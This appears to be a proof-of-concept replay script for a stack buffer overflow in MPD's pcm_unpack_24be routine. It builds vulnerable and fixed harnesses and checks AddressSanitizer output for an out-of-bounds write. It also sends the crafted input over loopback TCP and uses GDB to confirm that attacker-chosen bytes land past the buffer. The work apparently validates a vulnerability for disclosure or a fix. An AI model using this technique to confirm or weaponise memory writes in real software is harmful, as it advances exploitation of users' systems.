#!/bin/sh
# Replay all MPD pcm_unpack_24be stages. Loopback only; no external probes.
set -u
cd "$(dirname "$0")"
E=evidence
mkdir -p "$E"
PORT=18443
pass=0
fail=0

g++ -std=c++17 -O1 -g -fsanitize=address -DFN_INC='"fn.inc"' -DUNPACK_SLOTS=1365 harness.cpp -o asan-vuln
g++ -std=c++17 -O1 -g -fsanitize=address -DFN_INC='"fn.inc"' -DUNPACK_SLOTS=1366 harness.cpp -o asan-fixed
g++ -std=c++17 -O0 -g -fno-stack-protector -DFN_INC='"fn.inc"' -DUNPACK_SLOTS=1365 harness.cpp -o plain-vuln
./asan-vuln gen "$E/wire-attack.bin"

expect() {
  desc=$1; file=$2; pattern=$3
  if grep -q "$pattern" "$file"; then
    pass=$((pass + 1)); echo "PASS $desc"
  else
    fail=$((fail + 1)); echo "FAIL $desc (missing: $pattern)"
  fi
}
expect_not() {
  desc=$1; file=$2; pattern=$3
  if grep -q "$pattern" "$file"; then
    fail=$((fail + 1)); echo "FAIL $desc (unexpected: $pattern)"
  else
    pass=$((pass + 1)); echo "PASS $desc"
  fi
}

printf '\n[R1/R2/R3] pinned verbatim sink, attack body, 1365 slots\n'
./asan-vuln file "$E/wire-attack.bin" 4096 > "$E/asan-vuln-attack.out" 2>&1 || true
expect "vuln ASan stack-buffer-overflow" "$E/asan-vuln-attack.out" "AddressSanitizer: stack-buffer-overflow"
expect "vuln ASan WRITE of size 4" "$E/asan-vuln-attack.out" "WRITE of size 4"
expect "vuln sink frame" "$E/asan-vuln-attack.out" "pcm_unpack_24be"
expect "vuln chosen tail bytes" "$E/asan-vuln-attack.out" "tail=444142"
expect "vuln 1365-slot allocation" "$E/asan-vuln-attack.out" "slots=1365"

printf '\n[control] safe length 4095 (4095/3 = 1365 exact writes)\n'
./asan-vuln file "$E/wire-attack.bin" 4095 > "$E/asan-vuln-safe.out" 2>&1 || true
expect_not "safe clean" "$E/asan-vuln-safe.out" "AddressSanitizer"
expect "safe reached sink" "$E/asan-vuln-safe.out" "logical_len=4095"

printf '\n[control] fixed allocation ceil(4096/3)=1366\n'
./asan-fixed file "$E/wire-attack.bin" 4096 > "$E/asan-fixed-attack.out" 2>&1 || true
expect_not "fixed clean" "$E/asan-fixed-attack.out" "AddressSanitizer"
expect "fixed reached sink" "$E/asan-fixed-attack.out" "slots=1366"

printf '\n[R1/R2/R3] real loopback TCP wire, verbatim sink\n'
./asan-vuln tcp "$PORT" 4096 > "$E/tcp-vuln-attack.out" 2>&1 &
pid=$!
i=0
while ! grep -q "LISTEN 127.0.0.1:$PORT" "$E/tcp-vuln-attack.out" 2>/dev/null && [ $i -lt 50 ]; do
  sleep 0.1; i=$((i + 1))
done
python3 sendwire.py 127.0.0.1 "$PORT" "$E/wire-attack.bin" > "$E/tcp-send.out" 2>&1
wait "$pid" || true
expect "tcp listener reached" "$E/tcp-vuln-attack.out" "LISTEN 127.0.0.1:$PORT"
expect "tcp wire sent" "$E/tcp-send.out" "WIRE_SENT 4098"
expect "tcp ASan WRITE" "$E/tcp-vuln-attack.out" "AddressSanitizer: stack-buffer-overflow"
expect "tcp chosen tail" "$E/tcp-vuln-attack.out" "tail=444142"

printf '\n[R4] GDB chosen-byte readback at unpack_buffer[1365]\n'
gdb -q -batch \
  -ex 'break pcm_unpack_24be' \
  -ex 'run file evidence/wire-attack.bin 4096' \
  -ex 'finish' \
  -ex 'print/x *(unsigned int *)(unpack_buffer + 1365)' \
  -ex 'print/x *(unsigned char *)(src + 4095)' \
  -ex 'quit' ./plain-vuln > "$E/gdb-chosen.out" 2>&1 || true
expect "gdb chosen store 0x444142" "$E/gdb-chosen.out" "0x444142"
expect "gdb chosen source byte 0x44" "$E/gdb-chosen.out" "0x44"

if [ "$fail" -eq 0 ]; then
  echo "RUN_ALL_OK $pass/0"
else
  echo "RUN_FAILED $pass/$fail"
fi
[ "$fail" -eq 0 ]
